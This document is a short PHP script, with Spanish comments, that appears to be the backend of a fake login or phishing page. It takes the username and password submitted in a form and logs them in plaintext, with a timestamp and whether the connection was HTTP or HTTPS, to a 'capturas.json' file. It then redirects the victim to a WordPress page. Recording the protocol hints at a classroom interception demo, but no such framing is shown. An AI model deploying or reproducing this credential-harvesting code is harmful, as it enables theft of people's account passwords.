<?php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $archivo = __DIR__ . '/capturas.json';
    
    // Lee las capturas anteriores o crea una lista vacía si no existe
    $datos = file_exists($archivo) ? json_decode(file_get_contents($archivo), true) : [];
    if (!is_array($datos)) {
        $datos = [];
    }

    // Detecta si la petición entró por HTTP o HTTPS
    $esHttps = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') || $_SERVER['SERVER_PORT'] == 443;

    // Añade el nuevo registro
    $datos[] = [
        'hora'      => date('H:i:s'),
        'usuario'   => htmlspecialchars($_POST['usuario'] ?? '', ENT_QUOTES, 'UTF-8'),
        'password'  => htmlspecialchars($_POST['password'] ?? '', ENT_QUOTES, 'UTF-8'),
        'protocolo' => $esHttps ? 'HTTPS' : 'HTTP'
    ];

    // Guarda el archivo actualizado
    file_put_contents($archivo, json_encode($datos, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE));

    // Redirige a una página de WordPress de confirmación (ej. /conectado)
    header('Location: /conectado');
    exit;
}
?>